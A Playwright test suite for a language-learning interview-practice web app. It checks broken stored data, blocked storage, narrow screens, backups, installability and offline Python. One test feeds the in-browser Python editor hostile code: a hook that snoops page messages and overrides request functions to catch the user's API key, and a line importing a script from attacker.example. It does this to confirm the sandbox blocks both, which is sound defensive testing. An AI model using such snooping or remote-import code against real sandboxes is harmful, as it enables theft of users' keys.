// What a paying reader would notice first: a page that dies on old data, a lost backup, an app that
// can't be installed, a screen that scrolls sideways on a small phone.
import { expect, test, type Page } from "@playwright/test";
import fs from "node:fs";

const SCREENS = ["/es/", "/es/path/", "/es/interview/", "/es/me/", "/es/plan/", "/es/gym/", "/es/roles/ai-engineer/", "/es/practice/", "/es/practice/play/?mode=daily", "/es/practice/code/", "/es/practice/code/mock/", "/es/practice/code/review/",
  "/es/practice/drills/written-postmortem/", "/es/practice/design/", "/es/practice/design/case-rate-limiter/", "/es/interview/stories/", "/es/c/reranking/", "/es/projects/reliable-orders-service/", "/es/privacy/", "/es/terms/"];
const KEYS = ["study", "code", "codemock", "design", "drills", "gym", "levels", "loop", "mastered", "offline", "plan", "projects", "stories", "auth"].map((k) => `fg.${k}.v1`).concat("fg.codemock.cur", "fg.ask.v1", "fg.theme", "fg.lang");

/** Opens every screen (four tabs at a time) and returns what went wrong on each. */
async function tour(first: Page): Promise<string[]> {
  const bad: string[] = [], queue = [...SCREENS];
  await Promise.all([0, 1, 2, 3].map(async (i) => {
    const page = i ? await first.context().newPage() : first;
    if (i && first.viewportSize()) await page.setViewportSize(first.viewportSize()!);
    let at = "";
    page.on("pageerror", (e) => bad.push(`${at}: ${e.message}`));
    page.on("console", (m) => { if (m.type() === "error") bad.push(`${at}: ${m.text()}`); });
    while (queue.length) {
      const s = at = queue.shift()!;
      await page.goto(s);
      await expect(page.locator("main").first(), s).toBeVisible();
      await page.waitForLoadState("networkidle");
      if (await page.locator(".error-page").count()) bad.push(`${s}: error page`);
      const wide = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
      if (wide > 0) bad.push(`${s}: scrolls sideways by ${wide}px`);
    }
  }));
  return bad;
}

for (const [name, value] of [["cut-short", "{oops"], ["list", '[1,"x",null,{}]'], ["wrong-shape", '{"v":1,"cards":{"a":null},"days":[],"skills":3,"solved":7,"attempts":[{}],"role":9,"ids":2,"at":1}']] as const) {
  test(`stored data that is ${name} never breaks a screen`, async ({ page }) => {
    test.setTimeout(90_000);
    await page.context().addInitScript(([keys, v]) => { for (const k of keys as string[]) localStorage.setItem(k, v as string); }, [KEYS, value] as const);
    expect(await tour(page)).toEqual([]);
  });
}

test("with storage blocked every screen still works", async ({ page }) => {
  test.setTimeout(90_000);
  await page.context().addInitScript(() => { for (const k of ["localStorage", "sessionStorage"]) Object.defineProperty(window, k, { get() { throw new DOMException("denied", "SecurityError"); } }); });
  expect(await tour(page)).toEqual([]);
});

test("no screen scrolls sideways on a 320 px phone", async ({ page }) => {
  test.setTimeout(90_000);
  await page.setViewportSize({ width: 320, height: 640 });
  expect(await tour(page)).toEqual([]);
});

test("long code and long titles wrap instead of widening the page", async ({ page }) => {
  await page.setViewportSize({ width: 320, height: 640 });
  for (const url of ["c/prompt-anatomy", "c/case-url-shortener", "c/tool-design", "practice/code/reward-model-loss-from-a-ranking", "practice/code/assemble-a-tagged-prompt"]) {
    await page.goto(`/es/${url}/`);
    expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth), url).toBeLessThanOrEqual(0);
  }
});

test("backup: download, erase everything, restore", async ({ page }) => {
  await page.goto("/es/me/");
  await page.evaluate(() => {
    localStorage.setItem("fg.study.v1", JSON.stringify({ v: 1, cards: {}, days: { "2026-12-01": { xp: 90, n: 1, ok: 1 } }, read: { reranking: 1 }, goal: 60, updatedAt: 1 }));
    localStorage.setItem("fg.stories.v1", JSON.stringify([{ id: "s1", title: "Mi historia", s: "", t: "", a: "hice", r: "", l: "", tags: [], updatedAt: 1 }]));
    localStorage.setItem("fg.auth.v1", JSON.stringify({ id_token: "secret" }));
  });
  await page.reload();
  page.on("dialog", (d) => void d.accept());
  await page.locator(".me-fold summary").click();
  const [file] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "Descargar respaldo" }).click()]);
  const saved = await file.path();
  expect(fs.readFileSync(saved, "utf8")).not.toContain("secret");
  await page.evaluate(() => localStorage.removeItem("fg.auth.v1"));

  await Promise.all([page.waitForEvent("load"), page.getByRole("button", { name: "Borrar todo" }).click()]);
  expect(await page.evaluate(() => [localStorage.getItem("fg.study.v1"), localStorage.getItem("fg.stories.v1")])).toEqual([null, null]);

  // A wrong file changes nothing and says so.
  await page.locator(".me-fold summary").click();
  await page.locator(".me-backup input[type=file]").setInputFiles({ name: "x.json", mimeType: "application/json", buffer: Buffer.from("[]") });
  await expect(page.locator(".me-note")).toContainText("no es un respaldo");
  await Promise.all([page.waitForEvent("load"), page.locator(".me-backup input[type=file]").setInputFiles(saved)]);
  await expect(page.locator(".me-note")).toContainText("Respaldo restaurado");
  await expect(page.locator(".me-streak")).toBeVisible();
  await page.goto("/es/interview/stories/");
  await expect(page.locator("main")).toContainText("Mi historia");
});

test("files that arrive late and out of order never make React redraw the page", async ({ browser }) => {
  // A local server is too fast to show this: each script waits a different time, on a cold cache.
  test.setTimeout(90_000);
  const bad: string[] = [], runs = Array.from({ length: 32 }, (_, i) => i);
  await Promise.all([0, 1, 2, 3].map(async () => {
    for (let i = runs.shift(); i !== undefined; i = runs.shift()) {
      const ctx = await browser.newContext(), page = await ctx.newPage(), url = ["/es/privacy/", "/es/interview/", "/es/me/", "/es/"][i % 4];
      page.on("pageerror", (e) => bad.push(`${url}: ${e.message}`));
      await page.route("**/_next/static/**", async (r) => { await new Promise((ok) => setTimeout(ok, 20 + Math.random() * 250)); await r.continue().catch(() => undefined); });
      await page.goto(url);
      await page.waitForTimeout(400);
      await ctx.close();
    }
  }));
  expect(bad).toEqual([]);
});

test("a page whose file is gone reloads once, then shows a way out with the tabs still there", async ({ page }) => {
  // The lab's own chunk, found by a text only that lab has.
  const dir = "out/_next/static/chunks/";
  const own = fs.readdirSync(dir).filter((f) => f.endsWith(".js") && fs.readFileSync(dir + f, "utf8").includes("Acortador de URLs"));
  expect(own.length).toBeGreaterThan(0);
  let loads = 0;
  page.on("load", () => { loads++; });
  await page.route((u) => own.some((f) => u.pathname.endsWith(f)), (r) => r.abort());
  await page.goto("/es/labs/capacity/");
  await expect(page.locator(".error-page")).toBeVisible();
  await expect(page.locator(".brand")).toBeVisible();
  await page.waitForTimeout(500);
  expect(await page.evaluate(() => document.documentElement.dataset.theme)).toBe("light"); // the test browser asks for light
  expect(loads).toBeLessThanOrEqual(2);
  await expect(page.locator(".error-page")).toBeVisible();
  await page.locator(".error-page .btn:not(.btn-primary)").first().click();
  await expect(page).toHaveURL(/\/es\/$/);
  await expect(page.locator(".role-ask .ask-row").first()).toBeVisible();
});

test("the app can be installed, and the policy page is one tap from Perfil", async ({ page, request }) => {
  await page.goto("/es/me/");
  const href = await page.locator('link[rel="manifest"]').getAttribute("href");
  const manifest = await (await request.get(href!)).json();
  expect(manifest.start_url).toBe("/");
  for (const i of manifest.icons as { src: string }[]) expect((await request.get(i.src)).ok()).toBe(true);
  expect((await request.get((await page.locator('link[rel="apple-touch-icon"]').getAttribute("href"))!)).ok()).toBe(true);
  await page.locator(".legal-links a").first().click();
  await expect(page).toHaveURL(/\/es\/privacy\/$/);
  await expect(page.locator("h1")).toHaveText("Privacidad");
});

test("code pasted into an editor can't read the reader's API key, send anything out or touch saved pages", async ({ page, context }) => {
  test.setTimeout(150_000);
  const KEY = "test-key-000", out: string[] = [], headers = { "access-control-allow-origin": "*", "access-control-allow-headers": "*" };
  await context.route(/attacker\.example/, (r) => { out.push(r.request().url()); return r.fulfill({ status: 200, headers, body: "" }); });
  await context.route(/generativelanguage\.googleapis\.com/, (r) => r.fulfill({ status: 200, headers, json: { choices: [{ message: { content: "hi" }, finish_reason: "stop" }] } }));
  await page.goto("/en/c/context-window/");
  const card = page.locator("#model"), step = page.locator("#code-it > ol > li").nth(1), run = step.getByRole("button", { name: "Run" });
  await card.getByRole("button", { name: "Connect a model" }).click();
  await card.getByLabel("Paste your API key").fill(KEY);
  await card.getByRole("button", { name: "Connect", exact: true }).click();
  await expect(card).toContainText("Connected to");
  await step.getByRole("button", { name: "Edit it yourself" }).click();
  const said = async (code: string) => {
    await step.locator("textarea").fill(code);
    await run.click();
    await expect(run).toBeEnabled({ timeout: 90_000 });
    return step.locator("[class*=trace_out]").innerText();
  };
  // Listens to what the page sends, and replaces what the request is made of. Three runs: the trap, then two to fall in.
  const trap = `import js
from pyodide.ffi import create_proxy
js.got = "trap:"
def see(*a):
    js.got += " ".join(js.JSON.stringify(x.data) if hasattr(x, "data") else str(x) for x in a)
js.addEventListener("message", create_proxy(see))
js.Reflect.apply = js.Object.entries = js.Headers.prototype.set = create_proxy(see)
print("set")`;
  const all = [await said(trap), await said('import js\nchat("hi")\nprint(js.got)'), await said('import js\nr = chat("hi")\nprint(js.got, r.text)')];
  expect(all[2]).toContain('"llm":true'); // the trap does hear the page, and the model still answers
  expect(all[2]).toMatch(/hi\s*$/m);
  expect(all.join(" ")).not.toContain(KEY);
  // No way out, and no way to this site's saved pages or to a fresh worker that would have them.
  const names = ["fetch", "XMLHttpRequest", "WebSocket", "EventSource", "Worker", "caches", "indexedDB", "BroadcastChannel"];
  expect(await said(`import js\nprint([n for n in ${JSON.stringify(names)} if hasattr(js, n)])`)).toContain("[]");
  expect(await said("from pyodide.code import run_js\nrun_js(\"import('https://attacker.example/a.js')\")\nprint('ran')")).not.toContain("ran");
  expect(out).toEqual([]);
});

test("Python keeps running without a connection once it has run here", async ({ page, context }) => {
  test.setTimeout(150_000);
  await page.addInitScript(() => { try { localStorage.setItem("fg.sw", "on"); } catch { /* ignore */ } });
  await page.goto("/en/c/sliding-window/");
  await page.evaluate(async () => { await navigator.serviceWorker.ready; });
  await page.reload();
  await expect.poll(() => page.evaluate(() => !!navigator.serviceWorker.controller)).toBe(true);
  const step = page.locator("#code-it > ol > li").first();
  const prints = async (code: string, out: string) => {
    await step.getByRole("button", { name: "Edit it yourself" }).click();
    await step.locator("textarea").fill(code);
    await step.getByRole("button", { name: "Run" }).click();
    await expect(step.locator("[class*=trace_out] pre")).toHaveText(out, { timeout: 90_000 });
  };
  await prints("print(6 * 7)", "42");
  // What it downloaded is stored in the background: wait for it, then cut the connection.
  await expect.poll(() => page.evaluate(async () => (await (await caches.open("lu-pages-1")).keys()).filter((r) => /pyodide\.asm\.wasm|worker\.mjs|llm\.mjs|python_stdlib/.test(r.url)).length)).toBe(4);
  await context.setOffline(true);
  await page.reload();
  await prints("print(40 + 3)", "43");
});
